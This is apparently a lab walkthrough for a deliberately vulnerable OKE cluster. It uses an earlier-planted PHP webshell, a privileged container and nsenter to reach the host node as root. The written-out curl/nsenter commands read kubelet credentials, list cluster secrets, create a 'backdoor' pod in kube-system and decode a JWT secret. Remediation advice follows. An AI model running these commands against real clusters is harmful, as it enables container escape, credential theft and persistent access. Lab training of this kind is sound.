# OKE Breakout and Instance Metadata — Module 2

## Objective

Break out of the Kubernetes container to gain access to the **host node** using the privileged container, then extract kubelet credentials to create pods across the cluster.

## Prerequisites

- Completion of [[02-File Upload and Task Metadata]] (webshell access obtained)
- The webshell URL at `http://<LOADBALANCER_IP>/admin/uploads/shell.php`
- `curl` for webshell command execution

## Steps

### 1. Confirm Privileged Container

From the webshell, verify that the container is running in privileged mode:

```bash
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=cat+/proc/1/status|grep+Cap"
```

**Expected Response:**

```
CapEff: 0000003fffffffff
```

A full capability bitmask (`3fffffffff`) confirms the container has all Linux capabilities, including `SYS_ADMIN`.

### 2. Check for Container Escape Vectors

```bash
# Check if we can see host devices
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=ls+-la+/dev|head"

# Check if nsenter is available
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=which+nsenter"

# If nsenter is not available, install it
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=apt-get+update+&&+apt-get+install+-y+util-linux"
```

### 3. Break Out to the Host Node

Use `nsenter` to escape the container namespace and access the host:

```bash
# Enter the host's namespaces via PID 1
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+bash+-c+'id'"
```

**Expected Response:**

```
uid=0(root) gid=0(root) groups=0(root)
```

You are now executing commands as **root on the OKE worker node**.

### 4. Access the Host Filesystem

```bash
# List host root filesystem
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+ls+-la+/"

# Check OKE-specific paths
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+ls+-la+/var/lib/kubelet/"
```

### 5. Read Kubelet Credentials

OKE worker nodes store kubelet credentials for cluster authentication:

```bash
# Read kubelet kubeconfig
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+cat+/var/lib/kubelet/kubeconfig"

# Read kubelet client certificate
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+ls+-la+/etc/kubernetes/"
```

Save the kubelet kubeconfig to your local machine.

### 6. Use Kubelet Credentials to Enumerate the Cluster

From the host node (via nsenter) or locally with extracted credentials:

```bash
# List all pods across all namespaces
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+kubectl+--kubeconfig=/var/lib/kubelet/kubeconfig+get+pods+-A"

# List all secrets
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+kubectl+--kubeconfig=/var/lib/kubelet/kubeconfig+get+secrets+-A"

# List all namespaces
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+kubectl+--kubeconfig=/var/lib/kubelet/kubeconfig+get+namespaces"
```

### 7. Create a Privileged Pod Across the Cluster

```bash
# Create a backdoor pod using kubelet credentials
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+kubectl+--kubeconfig=/var/lib/kubelet/kubeconfig+run+backdoor+--image=alpine+--restart=Never+--command+--+sleep+infinity+-n+kube-system"
```

### 8. Access Kubernetes Secrets

```bash
# Read the HR app secrets
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=nsenter+--target+1+--mount+--uts+--ipc+--net+--pid+--+kubectl+--kubeconfig=/var/lib/kubelet/kubeconfig+get+secret+hr-secrets+-n+hr-payroll+-o+yaml"
```

**Expected Response:**

```yaml
data:
  api-key: b2NpZ29hdC1pbnNlY3VyZS1hcGkta2V5LTEyMzQ1
  db-password: ""
  jwt-secret: VDJCWUw2I116Yz5CeXV6dQ==
```

Decoded: `jwt-secret` = `T2BYL6#]zc>Byuzu` (same JWT secret as Module 1).

## Expected Output

- Container confirmed as privileged (full capabilities)
- `nsenter` breakout to host node as root
- Kubelet credentials extracted
- Cluster-wide pod listing across all namespaces
- Kubernetes secrets accessed including JWT secret and API key
- Ability to create privileged pods in any namespace

## Explanation

### Why It Works

**Privileged Container:** The HR application deployment explicitly sets `privileged: true`:

```hcl
security_context {
  privileged = true
  capabilities {
    add = ["SYS_ADMIN"]
  }
}
```

A privileged container has access to all host devices and can see all processes on the host. This allows `nsenter` to enter the host's process namespaces.

**`nsenter` Breakout:** The command `nsenter --target 1 --mount --uts --ipc --net --pid -- bash` enters all namespaces of PID 1 on the host. Since the container shares the host's PID namespace (privileged mode), it can see the host's init process and enter its namespaces.

**OKE Worker Node Auth:** OKE worker nodes use instance principal authentication. The kubelet process runs with credentials that allow:
- Creating and managing pods on the local node
- Accessing secrets and configmaps
- Interacting with the Kubernetes API

**Cluster Admin Service Account:** The HR app uses a service account bound to `cluster-admin`:

```hcl
resource "kubernetes_cluster_role_binding" "hr_app_admin" {
  role_ref {
    kind      = "ClusterRole"
    name      = "cluster-admin"
  }
  subject {
    kind      = "ServiceAccount"
    name      = "hr-app-sa"
    namespace = "hr-payroll"
  }
}
```

This means the service account token (available at `/var/run/secrets/kubernetes.io/serviceaccount/token`) has cluster-admin privileges.

### OCI Context

OKE worker nodes are OCI compute instances that run the Kubernetes runtime. When a pod is privileged and shares the host's PID namespace, it can access the node's:

- **Instance metadata** at `169.254.169.254` (instance principal tokens)
- **Kubelet credentials** at `/var/lib/kubelet/kubeconfig`
- **Host filesystem** including all node configuration
- **Network namespace** with full access to node networking

The OKE worker dynamic group policy grants `manage all-resources`, meaning the instance principal token from the node provides full compartment access.

### Attack Chain

```
Privileged container (securityContext.privileged: true)
        │
        ▼
nsenter --target 1 → host namespace escape
        │
        ▼
Root access on OKE worker node
        │
        ▼
Read /var/lib/kubelet/kubeconfig → kubelet credentials
        │
        ▼
kubectl with kubelet auth → cluster-wide access
        │
        ▼
Extract secrets, create backdoor pods
(continues in [[04-IAM Privilege Escalation]])
```

### Remediation

1. **Never use `privileged: true`:** Run containers with minimal capabilities. Use `drop: ["ALL"]` and add only what is needed.
2. **Use Pod Security Standards:** Enforce `restricted` or `baseline` policies via OKE Pod Security Admission or OPA Gatekeeper.
3. **Restrict kubelet access:** Use OKE's built-in security features to limit kubelet API access.
4. **Avoid cluster-admin bindings:** Use specific RBAC roles with minimum required permissions.
5. **Use network policies:** Prevent pods from reaching the metadata endpoint.
6. **Enable OKE audit logging:** Monitor for suspicious kubectl commands from nodes.
